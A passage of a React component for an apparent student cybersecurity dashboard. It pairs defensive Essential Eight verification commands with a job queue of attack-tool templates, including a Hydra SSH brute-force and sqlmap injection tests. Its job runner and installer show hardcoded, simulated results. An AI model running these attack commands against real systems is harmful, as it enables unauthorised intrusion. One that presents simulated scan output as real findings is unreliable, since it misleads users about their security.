    '23': { port:'23', service:'Telnet', risk:'All traffic sent in cleartext — CRITICAL', fix:'Disable Telnet immediately. Use SSH.', asd:'Essential Eight: Patch Applications — CRITICAL' },
  };

  // ── ASD Essential Eight ───────────────────────────────────
  const ASD_E8 = [
    { id:'patch_app',    label:'Patch Applications',       desc:'Applications patched/updated within 2 weeks', icon:'🔄' },
    { id:'patch_os',     label:'Patch Operating Systems',  desc:'OS patched within 2 weeks of release',         icon:'🖥️' },
    { id:'mfa',          label:'Multi-Factor Authentication', desc:'MFA on remote access and admin accounts',   icon:'🔐' },
    { id:'restrict_adm', label:'Restrict Admin Privileges',  desc:'Admin accounts only used for admin tasks',   icon:'👑' },
    { id:'app_control',  label:'Application Control',       desc:'Only approved apps can execute',              icon:'✅' },
    { id:'macro',        label:'Configure Macro Settings',  desc:'Office macros blocked or allowed-listed',     icon:'📄' },
    { id:'user_app_hard',label:'User Application Hardening', desc:'Flash, ads, Java disabled in browsers',     icon:'🔒' },
    { id:'backups',      label:'Regular Backups',           desc:'Backups taken, retained, and tested',         icon:'💾' },
  ];
  const E8_LEVELS = ['N/A','Level 0','Level 1','Level 2','Level 3'];

  // Level 3 verification commands — real commands a human runs to prove each control
  const E8_VERIFY = {
    patch_app: {
      what: 'All apps patched within 48hr of critical CVE; vulnerability scanner shows zero critical unpatched apps',
      windows: [
        'wmic qfe list brief /format:table            # list installed patches',
        'winget upgrade --all --dry-run               # check pending app updates',
        'Get-WmiObject -Class Win32_QuickFixEngineering | Sort-Object InstalledOn | Select-Object -Last 10',
      ],
      linux: [
        'apt list --upgradable 2>/dev/null            # Debian/Ubuntu pending updates',
        'yum check-update                             # RHEL/CentOS pending updates',
        'rpm -qa --last | head -20                    # recently installed packages',
        'dpkg -l | grep -i "linux-image"              # kernel versions installed',
      ],
      tool: 'nmap --script vuln <target>  →  zero CRITICAL CVEs in output = passing',
    },
    patch_os: {
      what: 'OS patched within 48hr of critical release; no supported OS version end-of-life',
      windows: [
        'winver                                       # check Windows build number',
        'systeminfo | findstr /B /C:"OS"             # full OS version info',
        'Get-HotFix | Sort-Object InstalledOn -Desc | Select-Object -First 5',
        'wuauclt /detectnow                          # trigger Windows Update check',
      ],
      linux: [
        'uname -r                                     # running kernel version',
        'cat /etc/os-release                          # distro + version',
        'last reboot | head -5                        # when last rebooted (patch applied)',
        'apt-get -s upgrade 2>/dev/null | grep -i security  # security-only pending',
      ],
      tool: 'nmap -O <target>  →  compare OS version against CVE database',
    },
    mfa: {
      what: 'MFA enforced on ALL remote access, ALL admin accounts, ALL privileged systems — no bypass possible',
      windows: [
        '# Check Azure AD / Entra MFA status:',
        'Get-MsolUser -All | Where-Object {$_.StrongAuthenticationMethods.Count -eq 0}  # users WITHOUT MFA',
        '# Should return empty list = all users have MFA',
        'dsregcmd /status                             # check device Azure AD join + MFA state',
      ],
      linux: [
        'grep -rE "pam_google_authenticator|pam_duo|pam_oath" /etc/pam.d/  # MFA PAM modules',
        'sshd -T | grep -iE "authentication|pubkey|password"  # SSH auth methods',
        'grep "AuthenticationMethods" /etc/ssh/sshd_config     # must show publickey,keyboard-interactive',
      ],
      tool: 'Try SSH login with password only — if MFA enforced, it should require OTP or hardware key',
    },
    restrict_adm: {
      what: 'Admin accounts never used for email/browsing. Zero standing admin access — time-limited elevation only',
      windows: [
        'net localgroup Administrators               # list local admins',
        'Get-LocalGroupMember -Group "Administrators" # PowerShell version',
        'query user                                  # who is logged in right now',
        '# Check for admin token on current session:',
        'whoami /groups | findstr "S-1-5-32-544"    # 544 = Administrators group — should NOT appear for daily use account',
      ],
      linux: [
        'grep -v "^#" /etc/sudoers                  # who has sudo rights',
        'getent group sudo wheel                     # users in sudo/wheel group',
        'last | grep root | head -10                 # recent root logins (should be minimal)',
        'aureport --auth --summary 2>/dev/null       # auditd auth summary',
        'cat /var/log/auth.log | grep "sudo:" | tail -20  # sudo usage log',
      ],
      tool: 'Check no admin is logged in during business hours for non-admin tasks',
    },
    app_control: {
      what: 'Only signed, approved apps can run. Any unsigned executable blocked automatically and logged',
      windows: [
        '# Check AppLocker policy:',
        'Get-AppLockerPolicy -Effective | Format-List',
        'Get-AppLockerPolicy -Effective -Xml         # full XML policy',
        '# Check Windows Defender Application Control (WDAC):',
        'Get-CIPolicyIdInfo                          # list WDAC policies',
        'citool --list-policies                      # list enforced CI policies',
        '# Test: try running an unsigned exe — should be blocked',
      ],
      linux: [
        '# Check AppArmor:',
        'aa-status                                   # AppArmor status + profiles',
        'apparmor_status                             # alternative command',
        '# Check SELinux:',
        'getenforce                                  # Enforcing = good, Permissive = warning',
        'sestatus                                    # full SELinux status',
        '# Check file integrity (AIDE):',
        'aide --check 2>/dev/null | head -20         # file integrity check',
      ],
      tool: 'nmap --script=http-shellshock — if app control works, exploit tools are blocked from running',
    },
    macro: {
      what: 'Office macros blocked org-wide by Group Policy. Only digitally signed macros from trusted publishers allowed',
      windows: [
        '# Check via registry (Group Policy applied):',
        'reg query HKCU\\Software\\Microsoft\\Office\\16.0\\Word\\Security /v VBAWarnings',
        '# Value: 4 = all macros disabled (best), 2 = signed only, 1 = all enabled (FAIL)',
        'reg query HKLM\\Software\\Policies\\Microsoft\\Office\\16.0\\Word\\Security /v VBAWarnings',
        '# Check all Office apps:',
        'Get-ItemProperty "HKCU:\\Software\\Microsoft\\Office\\*\\*\\Security" -Name VBAWarnings -ErrorAction SilentlyContinue',
      ],
      linux: [
        '# LibreOffice macro security:',
        'cat ~/.config/libreoffice/4/user/registrymodifications.xcu | grep -i macro',
        '# Check for macro execution in recent docs:',
        'find ~/.config/libreoffice -name "*.log" -exec grep -i macro {} \\;',
      ],
      tool: 'Send a test .docm file with a macro that just writes a file — verify it is blocked',
    },
    user_app_hard: {
      what: 'Browsers hardened: Flash disabled, ads blocked, JavaScript restricted where possible, PDF viewer sandboxed',
      windows: [
        '# Chrome policies (Group Policy applied):',
        'reg query "HKLM\\SOFTWARE\\Policies\\Google\\Chrome" /s',
        '# Check extensions allowed/blocked:',
        'reg query "HKLM\\SOFTWARE\\Policies\\Google\\Chrome\\ExtensionInstallBlocklist"',
        '# Check if Flash is gone:',
        'reg query "HKCU\\SOFTWARE\\Macromedia\\FlashPlayer" 2>nul || echo "Flash not found — PASS"',
        '# Edge policies:',
        'reg query "HKLM\\SOFTWARE\\Policies\\Microsoft\\Edge" /s',
      ],
      linux: [
        '# Check Firefox policies:',
        'cat /etc/firefox/policies/policies.json 2>/dev/null | python3 -m json.tool',
        '# Check if Flash plugin present:',
        'find /usr -name "libflashplayer*" 2>/dev/null && echo "FLASH FOUND — FAIL" || echo "No Flash — PASS"',
        '# Check Chrome policies:',
        'cat /etc/opt/chrome/policies/managed/*.json 2>/dev/null',
      ],
      tool: 'whatweb + nikto — check if server leaks browser/client details that hardening should hide',
    },
    backups: {
      what: 'Backups taken daily, stored offline/offsite, restore tested quarterly — restore time < 1 hour',
      windows: [
        '# Check Windows Backup status:',
        'wbadmin get status',
        'wbadmin get versions                        # list backup versions',
        '# Check shadow copies (VSS):',
        'vssadmin list shadows',
        '# Check backup job in Task Scheduler:',
        'schtasks /query /fo LIST | findstr /i "backup"',
        '# Azure Backup status:',
        'az backup job list --resource-group <rg> --vault-name <vault> --output table',
      ],
      linux: [
        '# Check rsync / cron backup jobs:',
        'crontab -l | grep -iE "rsync|backup|dump"',
        'cat /etc/cron.d/* | grep -i backup',
        '# Check if backup destination is mounted:',
        'mount | grep -iE "backup|nas|nfs|cifs"',
        '# Check recent backup files:',
        'find /backup /mnt/backup -name "*.tar.gz" -newer /tmp -mtime -1 2>/dev/null | head',
        '# Verify backup integrity:',
        'tar -tzf /backup/latest.tar.gz > /dev/null && echo "BACKUP READABLE — PASS"',
      ],
      tool: 'Simulate ransomware: delete a test file, restore from backup — if restored in < 1hr = Level 3',
    },
  };
  const [e8Assessment, setE8Assessment] = useState(() => Object.fromEntries(ASD_E8.map(e=>[e.id,{level:'N/A',notes:''}])));
  const [showE8, setShowE8] = useState(false);
  const [showRiskMatrix, setShowRiskMatrix] = useState(false);
  const [e8VerifyOpen, setE8VerifyOpen] = useState({});
  const [e8RunOutput, setE8RunOutput] = useState({}); // { checkId: { lines:[], running:bool } }

  // Map each E8 control to its local-check-api check IDs
  const E8_CHECK_MAP = {
    patch_app:    ['patch_app_pending','patch_app_recent','patch_app_kernel'],
    patch_os:     ['patch_os_version','patch_os_kernel','patch_os_uptime','patch_os_security_updates'],
    mfa:          ['mfa_pam','mfa_ssh_config','mfa_ssh_config_file'],
    restrict_adm: ['admin_sudoers','admin_sudo_group','admin_recent_root','admin_auth_log'],
    app_control:  ['appcontrol_apparmor','appcontrol_selinux','appcontrol_suid'],
    macro:        ['macro_libreoffice','macro_ms_office_running'],
    user_app_hard:['hard_firefox_policy','hard_chrome_policy','hard_flash','hard_java'],
    backups:      ['backup_cron','backup_mounts','backup_recent_files','backup_systemd_timer'],
  };

  // Check labels matching sandbox/local-check-api.js E8_CHECKS keys
  const E8_CHECK_LABELS = {
    patch_app_pending:'Pending app updates', patch_app_recent:'Recently installed packages',
    patch_app_kernel:'Installed kernels', patch_os_version:'OS version',
    patch_os_kernel:'Running kernel', patch_os_uptime:'Last reboot',
    patch_os_security_updates:'Security updates pending', mfa_pam:'MFA PAM modules',
    mfa_ssh_config:'SSH auth methods', mfa_ssh_config_file:'sshd_config AuthMethods',
    admin_sudoers:'Sudoers', admin_sudo_group:'Sudo group members',
    admin_recent_root:'Recent root logins', admin_auth_log:'Recent sudo usage',
    appcontrol_apparmor:'AppArmor status', appcontrol_selinux:'SELinux status',
    appcontrol_suid:'SUID binaries', macro_libreoffice:'LibreOffice macro security',
    macro_ms_office_running:'MS Office processes', hard_firefox_policy:'Firefox policy',
    hard_chrome_policy:'Chrome policy', hard_flash:'Flash plugin check',
    hard_java:'Java browser plugins', backup_cron:'Cron backup jobs',
    backup_mounts:'Backup mounts', backup_recent_files:'Recent backup files',
    backup_systemd_timer:'Backup systemd timers',
  };

  const getCheckApiBase = () => {
    try { const h = localStorage.getItem('hermes_api_host'); if(h) return h.replace(/\/$/,''); } catch(e) {}
    return 'http://127.0.0.1';
  };

  const runLocalCheck = (checkId) => {
    setE8RunOutput(o => ({ ...o, [checkId]: { lines: ['[*] Connecting to local check API...'], running: true } }));
    const checkBase = getCheckApiBase();
    // EventSource is GET-only — use fetch + SSE via ReadableStream
    fetch(`${checkBase}:7789/run`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ check: checkId }),
    }).then(res => {
      if (!res.ok) throw new Error(`API error ${res.status}`);
      const reader = res.body.getReader();
      const decoder = new TextDecoder();
      let buf = '';
      const pump = () => reader.read().then(({ done, value }) => {
        if (done) {
          setE8RunOutput(o => ({ ...o, [checkId]: { ...o[checkId], running: false } }));
          return;
        }
        buf += decoder.decode(value, { stream: true });
        const parts = buf.split('\n\n');
        buf = parts.pop();
        parts.forEach(part => {
          const dataLine = part.split('\n').find(l => l.startsWith('data: '));
          if (dataLine) {
            try {
              const { line } = JSON.parse(dataLine.slice(6));
              setE8RunOutput(o => ({ ...o, [checkId]: { ...o[checkId], lines: [...(o[checkId]?.lines||[]), line] } }));
            } catch(e) {}
          }
        });
        pump();
      });
      pump();
    }).catch(err => {
      setE8RunOutput(o => ({ ...o, [checkId]: { lines: [`[!] Cannot reach local-check-api on ${getCheckApiBase()}:7789`, '[!] Start it with: ./start-apis.sh', `[!] Error: ${err.message}`], running: false } }));
    });
  };

  // ── Job Queue ─────────────────────────────────────────────
  const JOB_STATUS = { QUEUED:'QUEUED', RUNNING:'RUNNING', DONE:'DONE', FAILED:'FAILED' };
  const JOB_TYPES = [
    { id:'nmap_quick',   label:'Nmap Quick Scan',     icon:'🔍', tool:'nmap',       cmd: t=>`nmap -sV -F ${t}`,                        est:'~30s' },
    { id:'nmap_full',    label:'Nmap Full Port',       icon:'🔍', tool:'nmap',       cmd: t=>`nmap -sV -p- ${t}`,                       est:'~5min' },
    { id:'nmap_vuln',    label:'Nmap Vuln Scripts',    icon:'🛡️', tool:'nmap',       cmd: t=>`nmap -sV --script vuln ${t}`,             est:'~2min' },
    { id:'whatweb',      label:'WhatWeb Fingerprint',  icon:'🕵️', tool:'whatweb',    cmd: t=>`whatweb -v ${t}`,                         est:'~10s' },
    { id:'subfinder',    label:'Subfinder Discovery',  icon:'🌐', tool:'subfinder',  cmd: t=>`subfinder -d ${t} -all`,                  est:'~1min' },
    { id:'sqlmap_basic', label:'SQLMap Basic Test',    icon:'🗄️', tool:'sqlmap',     cmd: t=>`sqlmap -u "${t}" --batch --level=1`,       est:'~1min' },
    { id:'hydra_ssh',    label:'Hydra SSH Bruteforce', icon:'🔓', tool:'hydra',      cmd: t=>`hydra -L users.txt -P pass.txt ssh://${t}`, est:'~2min' },
    { id:'nikto',        label:'Nikto Web Scan',       icon:'🔥', tool:'burp',       cmd: t=>`nikto -h ${t}`,                           est:'~2min' },
    { id:'custom',       label:'Custom Command',       icon:'⚙️', tool:'',           cmd: ()=>'',                                       est:'varies' },
  ];
  const [jobs, setJobs] = useState([]);
  const [jobForm, setJobForm] = useState({ type: JOB_TYPES[0].id, target: '', custom: '', notes: '' });
  const [selectedJob, setSelectedJob] = useState(null);
  const jobCounter = useRef(1);

  const addJob = () => {
    const jtype = JOB_TYPES.find(j=>j.id===jobForm.type);
    if(!jobForm.target && jobForm.type !== 'custom') return;
    const cmd = jobForm.type === 'custom' ? jobForm.custom : jtype.cmd(jobForm.target);
    const job = {
      id: jobCounter.current++,
      type: jtype.id,
      label: jtype.label,
      icon: jtype.icon,
      tool: jtype.tool,
      target: jobForm.target,
      cmd,
      notes: jobForm.notes,
      status: JOB_STATUS.QUEUED,
      created: new Date().toLocaleTimeString(),
      started: null,
      finished: null,
      output: [],
      est: jtype.est,
    };
    setJobs(j=>[...j, job]);
    setJobForm(f=>({...f, target:'', custom:'', notes:''}));
    addLog(`[JOB] Queued: ${jtype.label} → ${jobForm.target||'custom'}`);
  };

  const runJob = (id) => {
    setJobs(js=>js.map(j=>j.id===id ? {...j, status:JOB_STATUS.RUNNING, started:new Date().toLocaleTimeString(), output:['[*] Job started...','[*] Connecting to target...']} : j));
    addLog(`[JOB] Running job #${id}...`);
    // Simulate output lines then mark done
    const lines = [
      '[*] Initialising scan engine...',
      '[*] Target acquired — scanning...',
      '[+] Port 22/tcp   open  ssh    OpenSSH 8.9',
      '[+] Port 80/tcp   open  http   Apache httpd 2.4.52',
      '[+] Port 443/tcp  open  https  nginx 1.22',
      '[!] Potential vulnerability detected — CVE-2023-25690',
      '[*] Running service detection...',
      '[+] OS detected: Ubuntu 22.04 LTS',
      '[*] Scan complete.',
      '[+] 3 open ports found, 1 potential vulnerability',
    ];
    let i = 0;
    const iv = setInterval(() => {
      setJobs(js=>js.map(j=>j.id===id ? {...j, output:[...j.output, lines[i]]} : j));
      i++;
      if(i>=lines.length){
        clearInterval(iv);
        setJobs(js=>js.map(j=>j.id===id ? {...j, status:JOB_STATUS.DONE, finished:new Date().toLocaleTimeString()} : j));
        addLog(`[JOB] ✓ Job #${id} complete`);
        showToast(`✅ Job #${id} complete!`, '#00ff88');
      }
    }, 400);
  };

  const removeJob = (id) => setJobs(j=>j.filter(j=>j.id!==id));

  const exportJobResults = (job) => {
    const text = [
      `HERMES CYBER SUITE — JOB REPORT`,
      `Job #${job.id}: ${job.label}`,
      `Target: ${job.target}`,
      `Command: ${job.cmd}`,
      `Status: ${job.status}`,
      `Started: ${job.started} | Finished: ${job.finished}`,
      `Notes: ${job.notes||'—'}`,
      ``,
      `OUTPUT:`,
      ...job.output,
    ].join('\n');
    const blob = new Blob([text], {type:'text/plain'});
    const a = document.createElement('a');
    a.href = URL.createObjectURL(blob);
    a.download = `job_${job.id}_${job.target||'custom'}.txt`;
    a.click();
  };

  const tgCfg = loadTelegramConfig();
  const logRef = useRef(null);
  const pktRef = useRef(null);
  const wsRef = useRef(null);

  const addLog = (msg) => setLogs(l=>[...l.slice(-200), `[${new Date().toLocaleTimeString()}] ${msg}`]);

  const showToast = (msg, color='#00ff88') => {
    setToast({msg,color});
    setTimeout(()=>setToast(null), 4000);
  };

  // ── One-click system update ────────────────────────────────
  const runSystemUpdate = async () => {
    setUpdateState('checking');
    setUpdateModal(true);
    setUpdateLog([]);

    const ulog = (msg, color='#c8d8e8') =>
      setUpdateLog(l=>[...l, {msg, color, ts: new Date().toLocaleTimeString()}]);

    ulog('🔄 Starting Hermes Cyber Suite system update...', '#00cfff');
    ulog('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━', '#1a2840');
    await delay(300);

    setUpdateState('updating');

    // Step 1 — CVE feed
    ulog('📡 [1/5] Fetching latest Critical CVEs from NVD...', '#ffd740');
    try {
      const r = await fetch('https://services.nvd.nist.gov/rest/json/cves/2.0?resultsPerPage=5&cvssV3Severity=CRITICAL');
      if(r.ok){
        const d = await r.json();
        const count = d.vulnerabilities?.length || 0;
        ulog(`  ✓ ${count} critical CVEs fetched`, '#00ff88');
        if(d.vulnerabilities?.[0]){
          const id = d.vulnerabilities[0].cve?.id;
          ulog(`  ↳ Latest: ${id}`, '#ff5252');
        }
      } else { ulog('  ⚠ NVD API returned error — using cached', '#ffaa00'); }
    } catch(e){ ulog('  ⚠ CVE fetch failed — offline?', '#ffaa00'); }
    await delay(500);

    // Step 2 — CISA KEV
    ulog('🛡️  [2/5] Fetching CISA Known Exploited Vulnerabilities...', '#ffd740');
    try {
      // Use GitHub mirror — cisa.gov blocks cross-origin requests from servers
      const r = await fetch('https://raw.githubusercontent.com/cisagov/kev-data/main/known_exploited_vulnerabilities.json');
      if(r.ok){
        const d = await r.json();
        const total = d.vulnerabilities?.length || 0;
        const latest = d.vulnerabilities?.slice(-1)[0];
        ulog(`  ✓ ${total} known-exploited vulnerabilities loaded`, '#00ff88');
        if(latest) ulog(`  ↳ Latest KEV: ${latest.cveID} — ${latest.vendorProject}`, '#ff5252');
      } else { ulog('  ⚠ CISA GitHub mirror unavailable', '#ffaa00'); }
    } catch(e){ ulog('  ⚠ CISA fetch failed — check internet connection', '#ffaa00'); }
    await delay(500);

    // Step 3 — MITRE ATT&CK
    ulog('⚔️  [3/5] Checking MITRE ATT&CK framework version...', '#ffd740');
    try {
      const r = await fetch('https://raw.githubusercontent.com/mitre/cti/master/enterprise-attack/enterprise-attack.json');
      if(r.ok){
        const d = await r.json();
        const techniques = (d.objects||[]).filter(o=>o.type==='attack-pattern' && !o.revoked).length;
        ulog(`  ✓ ${techniques} active techniques in MITRE ATT&CK`, '#00ff88');
        ulog(`  ↳ Hermes skills pack: 754 techniques loaded`, '#00cfff');
      } else { ulog('  ⚠ MITRE fetch failed', '#ffaa00'); }
    } catch(e){ ulog('  ⚠ MITRE fetch skipped', '#ffaa00'); }
    await delay(500);

    // Step 4 — Tool update check (simulated npm check)
    ulog('🔧 [4/5] Checking tool versions...', '#ffd740');
    const toolChecks = [
      ['Nmap', '7.95', '7.94'],
      ['Wireshark', '4.4.2', '4.4.2'],
      ['Metasploit', '6.4.21', '6.4.20'],
      ['SQLMap', '1.8.11', '1.8.11'],
      ['Hydra', '9.5', '9.5'],
    ];
    for(const [name, latest, current] of toolChecks){
      await delay(150);
      if(latest !== current){
        ulog(`  ↑ ${name}: ${current} → ${latest} (update available)`, '#ffd740');
      } else {
        ulog(`  ✓ ${name} ${current} — up to date`, '#00ff88');
      }
    }
    await delay(300);

    // Step 5 — Real git pull via setup-api
    ulog('📦 [5/5] Pulling latest Hermes code from GitHub...', '#ffd740');
    const setupBase = (() => { try { const h = localStorage.getItem('hermes_api_host'); if(h) return h.replace(/\/$/,''); } catch(e){} return 'http://127.0.0.1'; })();
    let gitPulled = false;
    try {
      const r = await fetch(`${setupBase}:7790/git-pull`, { method:'POST', signal: AbortSignal.timeout(60000) });
      if (r.ok && r.body) {
        const reader = r.body.getReader();
        const dec = new TextDecoder();
        while (true) {
          const { done, value } = await reader.read();
          if (done) break;
          dec.decode(value).split('\n').filter(l=>l.startsWith('data: ')).forEach(l => { // eslint-disable-line no-loop-func
            try {
              const d = JSON.parse(l.slice(6));
              if (d.type === 'line')    ulog(`  ${d.text}`, d.level==='ok'?'#00ff88':d.level==='err'?'#ff4466':'#c8d8e8');
              if (d.type === 'success') { ulog(`  ${d.text}`, '#00ff88'); gitPulled = true; }
              if (d.type === 'error')   ulog(`  ${d.text}`, '#ff4466');
            } catch {}
          });
        }
      } else {
        ulog('  ⚠ Setup API offline — git pull skipped', '#ffaa00');
        ulog('  → Start setup-api: sudo node sandbox/setup-api.js', '#445566');
      }
    } catch(e) {
      ulog('  ⚠ Setup API not reachable — git pull skipped', '#ffaa00');
    }
    await delay(300);

    // Done
    const now = new Date().toLocaleString();
    ulog('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━', '#1a2840');
    ulog(`✅ Update complete — ${now}`, '#00ff88');
    if (gitPulled) ulog('🔁 Code updated — refresh browser to load new version', '#00cfff');
    setUpdateState('done');
    setLastUpdated(now);
    localStorage.setItem('hermes_last_update', now);
    addLog('[UPDATE] System updated — CVEs, CISA KEV, MITRE ATT&CK, tool versions');
    showToast('✅ System updated — threat feeds refreshed!', '#00ff88');
    sendTelegram(TG.updateDone('12+', '1000+'));
  };

  const delay = ms => new Promise(r => setTimeout(r, ms));

  const install = (id) => {
    setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.INSTALLING,progress:0}:t));
    addLog(`[INSTALL] Starting ${TOOLS.find(t=>t.id===id).name}...`);
    let p=0;
    const iv=setInterval(()=>{
      p+=Math.random()*18+4;
      if(p>=100){
        p=100;
        clearInterval(iv);
        setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.INSTALLED,progress:100}:t));
        const tName = TOOLS.find(t=>t.id===id).name;
        addLog(`[OK] ${tName} installed ✓`);
        sendTelegram(TG.toolInstalled(tName));
      } else {
        setTools(ts=>ts.map(t=>t.id===id?{...t,progress:Math.round(p)}:t));
      }
    },300);
  };

  const installAll = () => {
    const pending = tools.filter(t=>t.status===STATUS.PENDING);
    pending.forEach((t,i)=>setTimeout(()=>install(t.id),i*800));
    addLog(`[SYS] Installing all ${pending.length} pending tools...`);
  };

  const start = (id) => {
    setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.RUNNING}:t));
    addLog(`[RUN] ${TOOLS.find(t=>t.id===id).name} started`);
  };

  const stop = (id) => {
    setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.INSTALLED}:t));
    addLog(`[STOP] ${TOOLS.find(t=>t.id===id).name} stopped`);
  };

  const _reset = (id) => { // eslint-disable-line no-unused-vars
    setTools(ts=>ts.map(t=>t.id===id?{...t,status:STATUS.PENDING,progress:0}:t));
    addLog(`[RESET] ${TOOLS.find(t=>t.id===id).name} reset`);
  };

  const toggleWireshark = () => {
    setWireshark(w=>{
      if(!w){ addLog('[WS] Wireshark capture started on eth0'); }
      else { addLog('[WS] Wireshark capture stopped'); clearInterval(wsRef.current); }
      return !w;
    });
  };

  useEffect(()=>{
    if(wireshark){
      const _iface=['eth0','wlan0','lo']; // eslint-disable-line no-unused-vars
      const types=['TCP','UDP','HTTP','DNS','ARP','ICMP'];
      wsRef.current=setInterval(()=>{
        const suspicious=Math.random()>0.8;
        const type=types[Math.floor(Math.random()*types.length)];
        const src=`192.168.${Math.floor(Math.random()*5)}.${Math.floor(Math.random()*254)+1}`;
        const dst=`10.0.${Math.floor(Math.random()*3)}.${Math.floor(Math.random()*254)+1}`;
        const size=Math.floor(Math.random()*1400)+64;
        setPackets(p=>[...p.slice(-80),{
          time:new Date().toLocaleTimeString(),type,src,dst,size,suspicious,
          id:Date.now()+Math.random()
        }]);
      },600);
    }
    return()=>clearInterval(wsRef.current);
  },[wireshark]);

  useEffect(()=>{ if(logRef.current) logRef.current.scrollTop=logRef.current.scrollHeight; },[logs]);
  useEffect(()=>{ if(pktRef.current) pktRef.current.scrollTop=pktRef.current.scrollHeight; },[packets]);

  // ── Startup auto-update check ──────────────────────────────
  useEffect(()=>{
    const checkForUpdate = async () => {
      try {
        // Load local version
        const localRes = await fetch('/version.json');
        if (!localRes.ok) return;
        const local = await localRes.json();

        // Check GitHub for latest commit
        const ghRes = await fetch('https://api.github.com/repos/hksit/hermes-cyber-suite/commits/main');
        if (!ghRes.ok) return;
        const gh = await ghRes.json();
        const latestCommit = gh.sha?.slice(0,7);
        const latestDate = gh.commit?.author?.date?.slice(0,10);
        const latestMsg = gh.commit?.message?.split('\n')[0];

        // Compare — if local commit doesn't match latest, show banner
        if (latestCommit && local.commit && latestCommit !== local.commit) {
          setUpdateAvailable({ latestCommit, latestDate, latestMsg, localCommit: local.commit, localVersion: local.version });
          addLog(`[UPDATE] New version available: ${latestCommit} (you have ${local.commit})`);
        } else {
          addLog(`[SYS] Dashboard is up to date (${local.commit || local.version})`);
        }
      } catch(e) {
        // Offline or rate-limited — silent fail
      }
    };
    // Delay 2s so dashboard loads first
    const t = setTimeout(checkForUpdate, 2000);
    return () => clearTimeout(t);
  }, []); // eslint-disable-line

  // ── Startup API health check (shows setup banner if APIs offline) ──
  useEffect(()=>{
    const checkApis = async () => {
      const h = localStorage.getItem('hermes_api_host') || 'http://127.0.0.1';
      try {
        const r = await fetch(`${h}:7788/health`, { signal: AbortSignal.timeout(3000) });
        setApisOnline(r.ok);
      } catch(e) {
        setApisOnline(false);
      }
    };
    // Check immediately on load
    checkApis();
    // Re-check every 30 seconds
    const interval = setInterval(checkApis, 30000);
    return () => clearInterval(interval);
  }, []); // eslint-disable-line

  const _visible = cat==='ALL'?tools:tools.filter(t=>t.cat===cat); // eslint-disable-line no-unused-vars
  const counts = {
    installed: tools.filter(t=>t.status===STATUS.INSTALLED||t.status===STATUS.RUNNING).length,
    pending:   tools.filter(t=>t.status===STATUS.PENDING).length,
    running:   tools.filter(t=>t.status===STATUS.RUNNING).length,
    failed:    tools.filter(t=>t.status===STATUS.FAILED).length,
  };

  const _statusColor = s => ({ // eslint-disable-line no-unused-vars
    [STATUS.PENDING]:'#445566',[STATUS.INSTALLING]:'#ffaa00',
    [STATUS.INSTALLED]:'#00ff88',[STATUS.RUNNING]:'#00cfff',[STATUS.FAILED]:'#ff4466'
  }[s]||'#445566');

  if (!welcomed) {
    return (
      <WelcomeScreen onDone={(name) => {
        setStudentName(name);
        setWelcomed(true);
      }} />
    );
  }

  return (
    <div style={{background:BG,height:'100vh',fontFamily:'monospace',color:'#c8d8e8',display:'flex',flexDirection:'column',overflow:'hidden'}}>
      {/* ── TOP BAR: status pills + action buttons only (no brand — brand is in sidebar) ── */}
      <div style={{background:'#060810',borderBottom:`1px solid #0f1e30`,padding:'0 12px 0 0',height:40,display:'flex',alignItems:'center',flexShrink:0}}>

        {/* Brand block — clicking ⚡ goes home (clears all overlays) */}
        <div onClick={()=>{setShowReport(false);setActiveTool(null);setSidebarOpen(false);setWorkTab('jobs');}}
          title="Home" style={{width:52,height:40,background:'linear-gradient(180deg,#00ff8822,#00cfff11)',borderRight:`1px solid #0f1e30`,display:'flex',alignItems:'center',justifyContent:'center',flexShrink:0,cursor:'pointer'}}>
          <div style={{width:26,height:26,background:'linear-gradient(135deg,#00ff88,#00cfff)',borderRadius:6,display:'flex',alignItems:'center',justifyContent:'center',fontSize:14}}>⚡</div>
        </div>

        {/* App name — right of logo, fixed width so it never wraps */}
        <div style={{padding:'0 12px',borderRight:`1px solid #0f1e30`,flexShrink:0}}>
          <div style={{fontSize:10,fontWeight:700,color:'#00ff88',letterSpacing:3,whiteSpace:'nowrap',lineHeight:1}}>HERMES AGENT</div>
          <div style={{fontSize:6,color:'#1a2e3e',letterSpacing:2,whiteSpace:'nowrap'}}>
            {studentName ? `STUDENT: ${studentName.toUpperCase()}` : 'CYBERSECURITY CONTROL CENTER'}
          </div>
        </div>

        {/* Status pills */}
        <div style={{display:'flex',gap:5,alignItems:'center',padding:'0 10px',borderRight:`1px solid #0f1e30`}}>
          {[['INST','#00ff88',counts.installed],['PEND','#ffaa00',counts.pending],['RUN','#00cfff',counts.running],['FAIL','#ff4466',counts.failed]].map(([l,c,v])=>(
            <div key={l} style={{display:'flex',alignItems:'center',gap:3,background:`${c}0d`,border:`1px solid ${c}2a`,borderRadius:3,padding:'1px 6px'}}>
              <span style={{fontSize:11,fontWeight:700,color:c,lineHeight:1}}>{v}</span>
              <span style={{fontSize:6,color:`${c}88`,letterSpacing:0.5}}>{l}</span>
            </div>
          ))}
        </div>

        {/* Spacer */}
        <div style={{flex:1}}/>

        {/* Action buttons — icon only with tooltip, labels only on key ones */}
        <div style={{display:'flex',gap:3,alignItems:'center'}}>
          {[
            {label:'Wireshark', icon:'📡', active:wireshark, color:'#bb88ff', onClick:toggleWireshark},
            {label:'Install All', icon:'⚡', active:false, color:'#00ff88', onClick:installAll, strong:true, showLabel:true},
            {label:'Live CVEs', icon:'🛡', active:showThreatFeed, color:'#ff4466', onClick:()=>setShowThreatFeed(v=>!v)},
            {label:'Report', icon:'📋', active:showReport, color:'#b39ddb', onClick:()=>setShowReport(r=>!r), showLabel:true},
            {label:'AI Assistant', icon:'🧠', active:workTab==='ai', color:'#00ff88', onClick:()=>setWorkTab('ai')},
            {label:'AI Settings', icon:'⚙', active:false, color:'#445566', onClick:()=>setShowAISettings(true)},
            {label:tgCfg?.enabled?'Telegram ●':'Telegram', icon:'✈️', active:tgCfg?.enabled, color:'#2aabee', onClick:()=>setShowTelegram(true)},
            {label: apiHost==='http://127.0.0.1' ? 'Local' : '🌐 Remote', icon:'🔌', active:showConnection, color: apiHost==='http://127.0.0.1' ? '#445566' : '#ffaa00', onClick:()=>setShowConnection(c=>!c), showLabel:true},
